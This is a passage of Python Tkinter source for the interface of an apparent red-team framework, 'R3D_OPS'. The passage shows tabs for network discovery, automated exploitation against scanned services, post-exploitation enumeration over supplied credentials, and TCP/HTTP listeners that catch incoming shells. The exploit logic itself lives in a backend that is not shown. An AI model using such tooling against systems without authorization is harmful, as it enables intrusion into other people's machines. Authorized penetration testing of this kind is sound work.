                            fg=color or C["dim"])

    def set_caps(self, text: str):
        self._caps.config(text=text)

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  OPTIONAL TABS (stubs that activate when backend supports them)          ║
# ╚══════════════════════════════════════════════════════════════════════════╝

class PlaybookTab(tk.Frame):
    def __init__(self, parent, app: "R3DApp"):
        super().__init__(parent, bg=C["panel"])
        self._app = app
        self._build()

    def _build(self):
        _l(self, "PLAYBOOKS", color=C["cyan"], font=FH).pack(
            anchor="w", padx=8, pady=6)
        _sep(self).pack(fill="x", padx=8)
        tb = _f(self); tb.pack(fill="x", padx=8, pady=6)
        _b(tb, "⟳ Refresh", cmd=self._load, w=12).pack(side="left", padx=4)
        _b(tb, "▶ Run",     cmd=self._run,  w=10,
           color=C["green"]).pack(side="left", padx=4)
        _b(tb, "New…",      cmd=self._new,  w=10,
           color=C["amber"]).pack(side="left", padx=4)
        cols = ("Name","Description","Steps","Last Run")
        frm, self._tv = _stree(self, cols, h=10)
        frm.pack(fill="both", expand=True, padx=8, pady=4)
        for col, w in zip(cols, (160, 300, 60, 160)):
            self._tv.column(col, width=w)
        self._load()

    def _load(self):
        self._tv.delete(*self._tv.get_children())
        d = Path("playbooks")
        d.mkdir(exist_ok=True)
        for f in sorted(d.glob("*.json")):
            try:
                data = json.loads(f.read_text())
                self._tv.insert("","end", values=(
                    data.get("name", f.stem),
                    data.get("description",""),
                    len(data.get("steps",[])),
                    data.get("last_run","never")))
            except Exception:
                pass

    def _run(self):
        sel = self._tv.selection()
        if not sel:
            return
        name = self._tv.item(sel[0])["values"][0]
        self._app._safe_put(("log", f"[*] Running playbook: {name}"))

    def _new(self):
        path = filedialog.asksaveasfilename(
            initialdir="playbooks",
            defaultextension=".json",
            filetypes=[("JSON","*.json")])
        if not path:
            return
        tpl = {"name": Path(path).stem,
               "description": "",
               "steps":       [],
               "last_run":    "never"}
        Path(path).write_text(json.dumps(tpl, indent=2))
        self._load()


class DatabaseTab(tk.Frame):
    def __init__(self, parent):
        super().__init__(parent, bg=C["panel"])
        self._build()

    def _build(self):
        _l(self, "HISTORY DATABASE", color=C["cyan"], font=FH).pack(
            anchor="w", padx=8, pady=6)
        _sep(self).pack(fill="x", padx=8)
        tb = _f(self); tb.pack(fill="x", padx=8, pady=6)
        _b(tb, "⟳ Reload", cmd=self._load, w=12).pack(side="left", padx=4)
        _b(tb, "🗑 Clear",  cmd=self._clear, w=10,
           color=C["red"]).pack(side="left", padx=4)
        cols = ("Target","Date","Findings","Critical","Report")
        frm, self._tv = _stree(self, cols, h=14)
        frm.pack(fill="both", expand=True, padx=8, pady=4)
        for col, w in zip(cols,(160,160,80,80,260)):
            self._tv.column(col, width=w)
        self._load()

    def _load(self):
        self._tv.delete(*self._tv.get_children())
        for f in sorted(Path("r3d_reports").glob("*.json"),
                        reverse=True):
            try:
                data = json.loads(f.read_text())
                self._tv.insert("","end", values=(
                    data.get("target","?"),
                    data.get("timestamp","")[:16],
                    data.get("total_findings",0),
                    data.get("critical_findings",0),
                    f.name))
            except Exception:
                pass

    def _clear(self):
        if not messagebox.askyesno("Clear history",
                                   "Delete all saved reports?"):
            return
        for f in Path("r3d_reports").glob("*.json"):
            f.unlink(missing_ok=True)
        self._load()


class DiscoverTab(tk.Frame):
    def __init__(self, parent, app: "R3DApp"):
        super().__init__(parent, bg=C["panel"])
        self._app = app
        self._build()

    def _build(self):
        _l(self, "NETWORK DISCOVERY", color=C["cyan"], font=FH).pack(
            anchor="w", padx=8, pady=6)
        _sep(self).pack(fill="x", padx=8)
        cr = _f(self); cr.pack(fill="x", padx=8, pady=6)
        _l(cr, "CIDR:").pack(side="left")
        self._cidr = _e(cr, width=160)
        self._cidr.insert(0, "192.168.1.0/24")
        self._cidr.pack(side="left", padx=4)
        _b(cr, "▶ Discover", cmd=self._discover,
           w=12, color=C["green"]).pack(side="left", padx=6)
        _b(cr, "■ Stop",     cmd=self._stop,
           w=10, color=C["red"]).pack(side="left", padx=4)
        cols = ("IP","Hostname","OS","Open Ports","Status")
        frm, self._tv = _stree(self, cols, h=14)
        frm.pack(fill="both", expand=True, padx=8, pady=4)
        for col, w in zip(cols,(120,180,80,200,80)):
            self._tv.column(col, width=w)
        self._running = False

    def _discover(self):
        cidr = self._cidr.get().strip()
        if not cidr:
            messagebox.showerror("Error","Enter CIDR"); return
        self._tv.delete(*self._tv.get_children())
        self._running = True

        def worker():
            nd = be.NetworkDiscovery(cidr)
            for host in nd.discover():
                if not self._running:
                    break
                ports = ", ".join(str(p) for p in host.get("open_ports",[]))
                self._app._safe_put(
                    ("discover_row",
                     (host["ip"], host.get("hostname",""),
                      host.get("os",""), ports,
                      host.get("status","up"))))
            self._app._safe_put(("log", f"[+] Discovery complete: {cidr}"))

        threading.Thread(target=worker, daemon=True).start()

    def _stop(self):
        self._running = False

    def add_row(self, row: tuple):
        self._tv.insert("","end", values=row)

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  MULTI-TARGET MANAGER                                                    ║
# ╚══════════════════════════════════════════════════════════════════════════╝

class MultiTargetManager(tk.Toplevel):
    def __init__(self, parent, callback: Callable[[List[str]], None]):
        super().__init__(parent)
        self.title("Multi-Target Manager")
        self.configure(bg=C["bg"])
        self.geometry("500x400")
        self._cb = callback
        self._build()

    def _build(self):
        _l(self, "Targets (one per line or comma-separated):",
           bg=C["bg"], color=C["dim"],
           font=FSM).pack(anchor="w", padx=8, pady=4)
        self._txt = scrolledtext.ScrolledText(
            self, bg=C["panel"], fg=C["text"],
            font=FMS, relief="flat")
        self._txt.pack(fill="both", expand=True, padx=8)
        br = _f(self, bg=C["bg"]); br.pack(fill="x", padx=8, pady=8)
        _b(br, "Import file…", cmd=self._import, w=14).pack(
            side="left", padx=4)
        _b(br, "OK", cmd=self._ok, w=10,
           color=C["green"]).pack(side="right", padx=4)
        _b(br, "Cancel", cmd=self.destroy, w=10).pack(
            side="right", padx=4)

    def _import(self):
        path = filedialog.askopenfilename(
            filetypes=[("Text","*.txt"),("All","*")])
        if path:
            self._txt.insert("end",
                             Path(path).read_text())

    def _ok(self):
        raw = self._txt.get("1.0","end")
        targets = [t.strip()
                   for part in re.split(r"[\n,]", raw)
                   for t in [part.strip()] if t]
        if targets:
            self._cb(targets)
        self.destroy()

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  MAIN APPLICATION                                                        ║
# ╚══════════════════════════════════════════════════════════════════════════╝

class R3DApp:
    VERSION = "11.0"

    def __init__(self):
        self.root = (TkinterDnD.Tk() if USE_DND else tk.Tk())
        self.root._app = self              # allow child widgets to find us
        self.root.title(f"R3D_OPS v{self.VERSION} — Red Team Framework")
        self.root.configure(bg=C["bg"])
        self.root.geometry("1440x860")
        self.root.minsize(1024, 640)

        self._q:      queue.Queue = queue.Queue()
        self._scan_thread: Optional[threading.Thread] = None
        self._stop_evt    = threading.Event()
        self._findings:   List[Dict] = []

        self.listener_mgr  = ListenerManager()
        self.plugin_manager= PluginManager(Path("plugins"))
        self.plugin_manager.load_all()
        self.c2_client: Optional[C2Client] = None

        self._apply_ttk_style()
        self._build_ui()
        self._caps_line()
        self.root.after(100, self._poll_queue)
        self.root.protocol("WM_DELETE_WINDOW", self._on_close)

    # ── TTK styling ────────────────────────────────────────────────────────
    def _apply_ttk_style(self):
        s = ttk.Style()
        try:
            s.theme_use("clam")
        except Exception:
            pass
        s.configure("TNotebook",
                    background=C["bg"],
                    borderwidth=0)
        s.configure("TNotebook.Tab",
                    background=C["panel"],
                    foreground=C["dim"],
                    padding=(10, 4),
                    font=FSM)
        s.map("TNotebook.Tab",
              background=[("selected", C["bg"])],
              foreground=[("selected", C["cyan"])])
        s.configure("Treeview",
                    background=C["panel"],
                    foreground=C["text"],
                    fieldbackground=C["panel"],
                    borderwidth=0,
                    rowheight=22,
                    font=FSM)
        s.configure("Treeview.Heading",
                    background=C["border"],
                    foreground=C["dim"],
                    font=FSM)
        s.map("Treeview",
              background=[("selected", C["blue"])],
              foreground=[("selected", C["text"])])
        s.configure("TCombobox",
                    fieldbackground=C["bg"],
                    background=C["border"],
                    foreground=C["text"],
                    arrowcolor=C["text"])
        s.configure("Vertical.TScrollbar",
                    background=C["border"],
                    troughcolor=C["bg"],
                    arrowcolor=C["muted"])
        s.configure("Horizontal.TScrollbar",
                    background=C["border"],
                    troughcolor=C["bg"],
                    arrowcolor=C["muted"])
        s.configure("TSeparator", background=C["border"])

    # ── UI build ───────────────────────────────────────────────────────────
    def _build_ui(self):
        # ── menu bar ──────────────────────────────────────────────────────
        mb = tk.Menu(self.root, bg=C["panel"], fg=C["text"],
                     activebackground=C["border"],
                     activeforeground=C["text"],
                     relief="flat", borderwidth=0)
        self.root.config(menu=mb)

        file_m = tk.Menu(mb, tearoff=0, bg=C["panel"], fg=C["text"],
                         activebackground=C["border"])
        file_m.add_command(label="Load session…",  command=self._menu_load_session)
        file_m.add_command(label="Save session…",  command=self._menu_save_session)
        file_m.add_separator()
        file_m.add_command(label="Quit",           command=self._on_close)
        mb.add_cascade(label="File",   menu=file_m)

        scan_m = tk.Menu(mb, tearoff=0, bg=C["panel"], fg=C["text"],
                         activebackground=C["border"])
        scan_m.add_command(label="Start scan",   command=self._start_scan)
        scan_m.add_command(label="Stop scan",    command=self._stop_scan)
        scan_m.add_command(label="Multi-target…",command=self._open_multi_target)
        mb.add_cascade(label="Scan",   menu=scan_m)

        rep_m = tk.Menu(mb, tearoff=0, bg=C["panel"], fg=C["text"],
                        activebackground=C["border"])
        rep_m.add_command(label="Open reports folder",
                          command=lambda: self._safe_put(
                              ("log","[*] Reports: " + str(Path("r3d_reports").resolve()))))
        rep_m.add_command(label="Compare two reports…",
                          command=self._compare_reports)
        mb.add_cascade(label="Reports", menu=rep_m)

        help_m = tk.Menu(mb, tearoff=0, bg=C["panel"], fg=C["text"],
                         activebackground=C["border"])
        help_m.add_command(label=f"About R3D_OPS v{self.VERSION}",
                           command=self._about)
        mb.add_cascade(label="Help", menu=help_m)

        # ── outer paned window ────────────────────────────────────────────
        outer = ttk.PanedWindow(self.root, orient="horizontal")
        outer.pack(fill="both", expand=True)

        # ── LEFT PANEL ────────────────────────────────────────────────────
        left = _f(self.root, bg=C["bg"])
        left.configure(width=290)
        outer.add(left, weight=0)

        # Logo / banner
        banner = _f(left, bg=C["bg"])
        banner.pack(fill="x", padx=6, pady=(8, 2))
        _l(banner, "R3D_OPS", color=C["red"],
           font=("Courier New", 18, "bold"),
           bg=C["bg"]).pack(side="left")
        _l(banner, f" v{self.VERSION}", color=C["dim"],
           font=("Courier New", 10),
           bg=C["bg"]).pack(side="left", pady=4)

        # Target input
        tf = _f(left, bg=C["bg"]); tf.pack(fill="x", padx=6, pady=4)
        _l(tf, "Target:", color=C["dim"],
           font=FSM, bg=C["bg"]).pack(anchor="w")
        self._target = _e(tf, width=280)
        self._target.pack(fill="x", pady=2)

        # Scan buttons
        bf = _f(left, bg=C["bg"]); bf.pack(fill="x", padx=6, pady=4)
        self._btn_start = _b(bf, "▶  START SCAN", cmd=self._start_scan,
                             w=18, color=C["green"])
        self._btn_start.pack(side="left", padx=2)
        self._btn_stop = _b(bf, "■  STOP", cmd=self._stop_scan,
                            w=8,  color=C["red"])
        self._btn_stop.pack(side="left", padx=2)
        self._btn_stop.config(state="disabled")

        # Progress
        pf = _f(left, bg=C["bg"]); pf.pack(fill="x", padx=6, pady=2)
        self._progress = ttk.Progressbar(pf, mode="indeterminate",
                                         length=260)
        self._progress.pack(fill="x")

        ttk.Separator(left, orient="horizontal").pack(
            fill="x", padx=6, pady=6)

        # Config panel
        self.cfg_panel = ConfigPanel(left)
        self.cfg_panel.pack(fill="x", padx=0)

        # Quick stats
        ttk.Separator(left, orient="horizontal").pack(
            fill="x", padx=6, pady=6)
        sf = _f(left, bg=C["bg"]); sf.pack(fill="x", padx=6)
        _l(sf, "Session stats", color=C["dim"],
           font=FSM, bg=C["bg"]).pack(anchor="w")
        self._stat_lbl = _l(sf, "No scan run yet",
                            color=C["muted"], font=FSM, bg=C["bg"])
        self._stat_lbl.pack(anchor="w")

        # ── RIGHT PANEL ───────────────────────────────────────────────────
        right = _f(self.root, bg=C["bg"])
        outer.add(right, weight=1)

        # Vertical split: notebook + console
        vpw = ttk.PanedWindow(right, orient="vertical")
        vpw.pack(fill="both", expand=True)

        nb_frame = _f(right, bg=C["bg"])
        vpw.add(nb_frame, weight=3)

        con_frame = _f(right, bg=C["bg"])
        vpw.add(con_frame, weight=1)

        # Console
        self.console = ConsolePane(con_frame)
        self.console.pack(fill="both", expand=True)

        # Notebook
        self._nb = ttk.Notebook(nb_frame)
        self._nb.pack(fill="both", expand=True)

        self._build_recon_tab()
        self.tab_findings  = FindingsTab(self._nb)
        self._build_exploit_tab()
        self._build_post_tab()
        self.tab_payload   = PayloadGeneratorTab(self._nb, self)
        self.tab_playbook  = PlaybookTab(self._nb, self) if HAS_PLAYBOOK else None
        self.tab_db        = DatabaseTab(self._nb)
        self.tab_discover  = DiscoverTab(self._nb, self) if HAS_DISCOVER else None
        self._build_reports_tab()
        self._build_plugins_tab()
        self._build_listeners_tab()
        self._build_c2_tab()

        tab_list = [
            (self.tab_recon,    "  📡 Recon     "),
            (self.tab_findings, "  ⚠  Findings  "),
            (self.tab_exploits, "  💀 Exploits  "),
            (self.tab_post,     "  🔧 Post-Expl "),
            (self.tab_payload,  "  🧨 Payloads  "),
        ]
        if self.tab_playbook:
            tab_list.append((self.tab_playbook,  "  📋 Playbooks "))
        tab_list.append((self.tab_db,            "  🗄  History  "))
        if self.tab_discover:
            tab_list.append((self.tab_discover,  "  🌐 Discovery "))
        tab_list += [
            (self.tab_reports,   "  📂 Reports   "),
            (self.tab_plugins,   "  🔌 Plugins   "),
            (self.tab_listeners, "  🎧 Listeners "),
            (self.tab_c2,        "  🖥  C2        "),
        ]
        for frame, label in tab_list:
            self._nb.add(frame, text=label)

        # Status bar
        self.status_bar = StatusBar(self.root)
        self.status_bar.pack(fill="x", side="bottom")

    # ── RECON TAB ──────────────────────────────────────────────────────────
    def _build_recon_tab(self):
        f = _f(self._nb)
        self.tab_recon = f
        _l(f, "RECONNAISSANCE", color=C["cyan"], font=FH).pack(
            anchor="w", padx=8, pady=6)
        _sep(f).pack(fill="x", padx=8)

        cols = ("Port","State","Service","Version","CVEs","Source")
        frm, self._tv_ports = _stree(f, cols, h=14)
        frm.pack(fill="both", expand=True, padx=8, pady=4)
        for col, w in zip(cols, (60, 60, 100, 200, 100, 80)):
            self._tv_ports.column(col, width=w)

        br = _f(f); br.pack(fill="x", padx=8, pady=4)
        _b(br, "Copy row",   cmd=self._recon_copy,   w=10).pack(
            side="left", padx=4)
        _b(br, "Export CSV", cmd=self._recon_export, w=12).pack(
            side="left", padx=4)

    def _recon_copy(self):
        sel = self._tv_ports.selection()
        if not sel:
            return
        vals = self._tv_ports.item(sel[0])["values"]
        self.root.clipboard_clear()
        self.root.clipboard_append("\t".join(str(v) for v in vals))

    def _recon_export(self):
        path = filedialog.asksaveasfilename(
            defaultextension=".csv",
            filetypes=[("CSV","*.csv")])
        if not path:
            return
        with open(path, "w", newline="", encoding="utf-8") as fh:
            w = csv.writer(fh)
            w.writerow(["Port","State","Service","Version","CVEs","Source"])
            for iid in self._tv_ports.get_children():
                w.writerow(self._tv_ports.item(iid)["values"])

    # ── EXPLOIT TAB ────────────────────────────────────────────────────────
    def _build_exploit_tab(self):
        f = _f(self._nb)
        self.tab_exploits = f
        _l(f, "EXPLOITS", color=C["cyan"], font=FH).pack(
            anchor="w", padx=8, pady=6)
        _sep(f).pack(fill="x", padx=8)
        cols = ("Service","Result","Credentials","Shell","Output","Timestamp")
        frm, self._tv_exploits = _stree(f, cols, h=10)
        frm.pack(fill="both", expand=True, padx=8, pady=4)
        for col, w in zip(cols,(120,70,160,140,260,140)):
            self._tv_exploits.column(col, width=w)
        br = _f(f); br.pack(fill="x", padx=8, pady=4)
        _b(br, "Run exploits",
           cmd=self._run_exploits, w=14,
           color=C["amber"]).pack(side="left", padx=4)
        _b(br, "Export CSV",
           cmd=self._exploit_export, w=12).pack(side="left", padx=4)

    def _run_exploits(self):
        services = [
            dict(zip(("port","state","service","version"),
                     self._tv_ports.item(iid)["values"][:4]))
            for iid in self._tv_ports.get_children()
        ]
        if not services:
            messagebox.showinfo("Exploits","Run a recon scan first."); return
        cfg   = self.cfg_panel.get_config()
        lhost = cfg.get("lhost","127.0.0.1")
        lport = int(cfg.get("lport", 4444))
        target= self._target.get().strip()
        self._safe_put(("log",
                        f"[*] Running exploits against {target} "
                        f"({len(services)} services)"))

        def worker():
            ex = be.AutoExploiterV10(target, lhost, lport)
            results = ex.run_all(services)
            for r in results:
                d = r.to_dict() if hasattr(r,"to_dict") else vars(r)
                self._safe_put(("exploit_row", d))
                self.plugin_manager.run_hook(
                    "post_exploit", target, d)
            self._safe_put(("log",
                            f"[+] Exploit run complete: "
                            f"{sum(1 for r in results if r.success)} "
                            f"/ {len(results)} succeeded"))
        threading.Thread(target=worker, daemon=True).start()

    def _exploit_export(self):
        path = filedialog.asksaveasfilename(
            defaultextension=".csv",
            filetypes=[("CSV","*.csv")])
        if not path:
            return
        with open(path,"w",newline="",encoding="utf-8") as fh:
            w = csv.writer(fh)
            w.writerow(["Service","Result","Credentials","Shell","Output","Timestamp"])
            for iid in self._tv_exploits.get_children():
                w.writerow(self._tv_exploits.item(iid)["values"])

    # ── POST-EXPLOIT TAB ───────────────────────────────────────────────────
    def _build_post_tab(self):
        f = _f(self._nb)
        self.tab_post = f
        _l(f, "POST-EXPLOITATION", color=C["cyan"], font=FH).pack(
            anchor="w", padx=8, pady=6)
        _sep(f).pack(fill="x", padx=8)

        cr = _f(f); cr.pack(fill="x", padx=8, pady=6)
        for label, key, default in (
                ("Host:", "_pe_host", ""),
                ("User:", "_pe_user", "root"),
        ):
            _l(cr, label).pack(side="left")
            e = _e(cr, width=140); e.insert(0, default)
            e.pack(side="left", padx=4)
            setattr(self, key, e)
        _l(cr, "Pass:").pack(side="left")
        self._pe_pass = _e(cr, width=140, show="*")
        self._pe_pass.pack(side="left", padx=4)

        btn_row = _f(f); btn_row.pack(fill="x", padx=8, pady=4)
        for label, fn, color in (
            ("System enum",  self._pe_enum,  C["cyan"]),
            ("Sudo check",   self._pe_sudo,  C["amber"]),
            ("SUID check",   self._pe_suid,  C["amber"]),
            ("Crontabs",     self._pe_cron,  C["muted"]),
        ):
            _b(btn_row, label, cmd=fn, w=12,
               color=color).pack(side="left", padx=4)

        _sep(f).pack(fill="x", padx=8, pady=4)
        self._pe_out = scrolledtext.ScrolledText(
            f, bg=C["bg"], fg=C["green"],
            font=FMS, relief="flat",
            highlightbackground=C["border"], highlightthickness=1)
        self._pe_out.pack(fill="both", expand=True, padx=8, pady=4)

    def _pe_run(self, action: str):
        host = self._pe_host.get().strip()
        user = self._pe_user.get().strip()
        pwd  = self._pe_pass.get()
        if not host:
            messagebox.showerror("Error","Host required"); return

        def worker():
            pe = be.PostExploitation(host, user, pwd)
            result = {
                "enum":  pe.enum_system,
                "sudo":  pe.check_sudo,
                "suid":  pe.check_suid,
                "cron":  pe.check_crontabs,
            }[action]()
            self._safe_put(("pe_out", f"[{action}] {host}\n{result}\n\n"))
        threading.Thread(target=worker, daemon=True).start()

    def _pe_enum(self): self._pe_run("enum")
    def _pe_sudo(self): self._pe_run("sudo")
    def _pe_suid(self): self._pe_run("suid")
    def _pe_cron(self): self._pe_run("cron")

    # ── REPORTS TAB ────────────────────────────────────────────────────────
    def _build_reports_tab(self):
        f = _f(self._nb)
        self.tab_reports = f
        _l(f, "REPORTS", color=C["cyan"], font=FH).pack(
            anchor="w", padx=8, pady=6)
        _sep(f).pack(fill="x", padx=8)

        tb = _f(f); tb.pack(fill="x", padx=8, pady=6)
        _b(tb, "⟳ Refresh",  cmd=self._reports_load, w=12).pack(
            side="left", padx=4)
        _b(tb, "Open",        cmd=self._reports_open, w=10).pack(
            side="left", padx=4)
        _b(tb, "Compare…",    cmd=self._compare_reports, w=12).pack(
            side="left", padx=4)
        _b(tb, "🗑 Delete",    cmd=self._reports_delete,
           w=10, color=C["red"]).pack(side="left", padx=4)

        cols = ("File","Target","Date","Findings","Critical")
        frm, self._tv_reports = _stree(f, cols, h=14)
        frm.pack(fill="both", expand=True, padx=8, pady=4)
        for col, w in zip(cols,(220,160,160,80,80)):
            self._tv_reports.column(col, width=w)

        self._reports_load()

    def _reports_load(self):
        self._tv_reports.delete(*self._tv_reports.get_children())
        for fp in sorted(Path("r3d_reports").glob("*.json"), reverse=True):
            try:
                data = json.loads(fp.read_text())
                self._tv_reports.insert("","end", values=(
                    fp.name,
                    data.get("target","?"),
                    data.get("timestamp","")[:16],
                    data.get("total_findings",0),
                    data.get("critical_findings",0)))
            except Exception:
                pass

    def _reports_open(self):
        sel = self._tv_reports.selection()
        if not sel:
            return
        name = self._tv_reports.item(sel[0])["values"][0]
        fp   = Path("r3d_reports") / name
        try:
            data = json.loads(fp.read_text())
            self._findings = data.get("findings",[])
            self.tab_findings.load(self._findings)
            self._nb.select(1)          # jump to findings
            self._safe_put(("log", f"[*] Loaded report: {name}"))
        except Exception as exc:
            messagebox.showerror("Open report", str(exc))

    def _reports_delete(self):
        sel = self._tv_reports.selection()
        if not sel:
            return
        name = self._tv_reports.item(sel[0])["values"][0]
        if messagebox.askyesno("Delete",f"Delete {name}?"):
            (Path("r3d_reports") / name).unlink(missing_ok=True)
            self._reports_load()

    def _compare_reports(self):
        p1 = filedialog.askopenfilename(
            title="Select report A",
            initialdir="r3d_reports",
            filetypes=[("JSON","*.json")])
        if not p1:
            return
        p2 = filedialog.askopenfilename(
            title="Select report B",
            initialdir="r3d_reports",
            filetypes=[("JSON","*.json")])
        if not p2:
            return
        try:
            be.compare_reports(Path(p1), Path(p2))
            self._safe_put(("log","[*] Compare result printed to stdout"))
        except Exception as exc:
            messagebox.showerror("Compare", str(exc))

    # ── PLUGINS TAB ────────────────────────────────────────────────────────
    def _build_plugins_tab(self):
        f = _f(self._nb)
        self.tab_plugins = f
        _l(f, "PLUGIN MANAGER", color=C["cyan"], font=FH).pack(
            anchor="w", padx=8, pady=6)
        _sep(f).pack(fill="x", padx=8)

        tb = _f(f); tb.pack(fill="x", padx=8, pady=4)
        _b(tb, "⟳ Reload",       cmd=self._plugins_reload,          w=12).pack(side="left", padx=4)
        _b(tb, "📁 Open folder",  cmd=self._plugins_open_folder,     w=14).pack(side="left", padx=4)
        _b(tb, "+ New plugin",    cmd=self._plugins_create_template, w=14, color=C["amber"]).pack(side="left", padx=4)
        _b(tb, "▶ Test hooks",    cmd=self._plugins_test_hook,       w=14, color=C["muted"]).pack(side="left", padx=4)

        cols = ("Name","Version","Description","Hooks","Status")
        frm, self._tv_plugins = _stree(f, cols, h=9)
        frm.pack(fill="both", expand=True, padx=8, pady=4)
        for col, w in zip(cols,(120,70,280,150,80)):
            self._tv_plugins.column(col, width=w)
        self._tv_plugins.bind("<<TreeviewSelect>>", self._plugins_on_sel)
        self._tv_plugins.bind("<Double-1>",         self._plugins_edit)

        _l(f, "Source preview:", color=C["muted"],
           font=FSM).pack(anchor="w", padx=8)
        self._plug_src = scrolledtext.ScrolledText(
            f, height=7, bg=C["bg"], fg=C["dim"],
            font=FMS, state="disabled", relief="flat",
            highlightbackground=C["border"], highlightthickness=1)
        self._plug_src.pack(fill="x", padx=8, pady=(2,4))

        self._plugins_reload()

    def _plugins_reload(self):
        self.plugin_manager.load_all()
        self._tv_plugins.delete(*self._tv_plugins.get_children())
        for name, pi in self.plugin_manager.plugins.items():
            hooks = [h for h in PluginManager.HOOKS
                     if any(getattr(fn, "__module__", "") == pi.path.stem
                            for fn in self.plugin_manager.hooks.get(h,[]))]
            self._tv_plugins.insert("","end", values=(
                name,
                pi.metadata.get("version","0.1"),
                pi.metadata.get("description",""),
                ",".join(hooks) or "—",
                "✓ Active" if pi.enabled else "✗ Off"))
        self._safe_put(("log",
                        f"[*] Plugins reloaded — "
                        f"{len(self.plugin_manager.plugins)} loaded"))

    def _plugins_on_sel(self, _=None):
        sel = self._tv_plugins.selection()
        if not sel:
            return
        name = self._tv_plugins.item(sel[0])["values"][0]
        pi   = self.plugin_manager.plugins.get(name)
        if not pi:
            return
        try:
            src = pi.path.read_text(encoding="utf-8")[:3000]
        except Exception as exc:
            src = f"Cannot read source: {exc}"
        self._plug_src.config(state="normal")
        self._plug_src.delete("1.0","end")
        self._plug_src.insert("end", src)
        self._plug_src.config(state="disabled")

    def _plugins_edit(self, _=None):
        sel = self._tv_plugins.selection()
        if not sel:
            return
        name = self._tv_plugins.item(sel[0])["values"][0]
        pi   = self.plugin_manager.plugins.get(name)
        if not pi:
            return
        try:
            if os.name == "nt":
                os.startfile(str(pi.path))
            else:
                for ed in ("xdg-open","open","gedit","nano"):
                    if subprocess.run(["which",ed],
                                      capture_output=True).returncode == 0:
                        subprocess.Popen([ed, str(pi.path)])
                        break
        except Exception as exc:
            messagebox.showerror("Editor", str(exc))

    def _plugins_open_folder(self):
        d = self.plugin_manager.plugins_dir
        d.mkdir(parents=True, exist_ok=True)
        try:
            if os.name == "nt":
                os.startfile(str(d))
            else:
                for cmd in (["xdg-open"],["open"]):
                    try:
                        subprocess.Popen(cmd + [str(d)]); break
                    except Exception:
                        pass
        except Exception as exc:
            messagebox.showerror("Open folder", str(exc))

    def _plugins_create_template(self):
        d = self.plugin_manager.plugins_dir
        d.mkdir(parents=True, exist_ok=True)
        name = f"plugin_{int(time.time())}.py"
        p    = d / name
        p.write_text(
            '"""\nR3D_OPS Plugin — rename and fill in the hooks you need.\n"""\n\n'
            'def register():\n'
            '    return {\n'
            '        "name":        "my_plugin",\n'
            '        "version":     "1.0",\n'
            '        "description": "What this plugin does",\n'
            '        "author":      "you",\n'
            '    }\n\n'
            '# ── available hooks ─────────────────────────────────────────\n'
            '# def pre_scan(target, config): ...\n'
            '# def post_scan(target, findings): ...\n'
            '# def pre_exploit(target, service): ...\n'
            '# def post_exploit(target, result): ...\n'
            '# def new_finding(finding): ...\n'
            '# def new_credential(cred): ...\n'
            '# def new_shell(shell_info): ...\n',
            encoding="utf-8")
        messagebox.showinfo("Template created", str(p))
        self._plugins_reload()

    def _plugins_test_hook(self):
        self.plugin_manager.run_hook("pre_scan", "TEST_TARGET", {})
        self._safe_put(("log","[*] Fired pre_scan hook on all loaded plugins"))

    # ── LISTENERS TAB ──────────────────────────────────────────────────────
    def _build_listeners_tab(self):
        f = _f(self._nb)
        self.tab_listeners = f
        _l(f, "LISTENERS", color=C["cyan"], font=FH).pack(
            anchor="w", padx=8, pady=6)
        _sep(f).pack(fill="x", padx=8)

        cr = _f(f); cr.pack(fill="x", padx=8, pady=6)
        _l(cr, "Type:").pack(side="left")
        self._lis_type = ttk.Combobox(cr,
                                      values=["tcp","http","https"],
                                      width=8)
        self._lis_type.set("tcp"); self._lis_type.pack(side="left", padx=4)
        _l(cr, "Host:").pack(side="left")
        self._lis_host = _e(cr, width=120)
        self._lis_host.insert(0,"0.0.0.0")
        self._lis_host.pack(side="left", padx=4)
        _l(cr, "Port:").pack(side="left")
        self._lis_port = _e(cr, width=60)
        self._lis_port.insert(0,"4444")
        self._lis_port.pack(side="left", padx=4)
        _b(cr, "▶ Start", cmd=self._listener_start,
           w=10, color=C["green"]).pack(side="left", padx=4)

        cols = ("ID","Type","Host","Port","Connections","Status")
        frm, self._tv_lis = _stree(f, cols, h=7)
        frm.pack(fill="both", expand=True, padx=8, pady=4)
        for col, w in zip(cols,(40,60,130,60,100,80)):
            self._tv_lis.column(col, width=w)
        self._tv_lis.bind("<Double-1>", self._listener_open_shell)

        br = _f(f); br.pack(fill="x", padx=8, pady=4)
        _b(br, "■ Stop selected", cmd=self._listener_stop,
           w=16, color=C["red"]).pack(side="left", padx=4)
        _b(br, "■ Stop all",      cmd=self._listener_stop_all,
           w=14, color=C["muted"]).pack(side="left", padx=4)
        _l(br, "Dbl-click row to open interactive shell",
           color=C["muted"], font=FSM).pack(side="left", padx=8)

        self._lis_id_counter = 0
        self._lis_entries: Dict[int, dict] = {}

    def _listener_start(self):
        ltype = self._lis_type.get()
        host  = self._lis_host.get().strip()
        try:
            port = int(self._lis_port.get())
        except ValueError:
            messagebox.showerror("Error","Invalid port"); return
        if not host:
            messagebox.showerror("Error","Host required"); return

        self._lis_id_counter += 1
        lid   = self._lis_id_counter
        entry = {"id": lid, "type": ltype, "host": host,
                 "port": port, "conns": [], "listener": None}
        self._lis_entries[lid] = entry
        row_id = self._tv_lis.insert("","end",
                                     values=(lid,ltype,host,port,0,"Starting…"))

        def on_connect(conn, addr):
            entry["conns"].append((conn, addr))
            self._safe_put(("log",
                            f"[+] Shell ← {addr[0]}:{addr[1]}"
                            f"  (listener {lid})"))
            try:
                self._tv_lis.set(row_id, "Connections",
                                 len(entry["conns"]))
            except Exception:
                pass

        try:
            lis = self.listener_mgr.create_listener(
                ltype, host, port, on_connect)
            entry["listener"] = lis
            self._tv_lis.set(row_id, "Status", "Active")
            self._safe_put(("log",
                            f"[*] Listener {lid} ({ltype})"
                            f" on {host}:{port}"))
        except Exception as exc:
            self._tv_lis.set(row_id, "Status", f"ERR: {exc}")
            self._safe_put(("log", f"[!] Listener failed: {exc}"))

    def _listener_stop(self):
        sel = self._tv_lis.selection()
        if not sel:
            return
        lid = int(self._tv_lis.item(sel[0])["values"][0])
        e   = self._lis_entries.pop(lid, None)
        if e and e.get("listener"):
            e["listener"].stop()
        self._tv_lis.delete(sel[0])
        self._safe_put(("log", f"[*] Listener {lid} stopped"))

    def _listener_stop_all(self):
        self.listener_mgr.stop_all()
        self._tv_lis.delete(*self._tv_lis.get_children())
        self._lis_entries.clear()
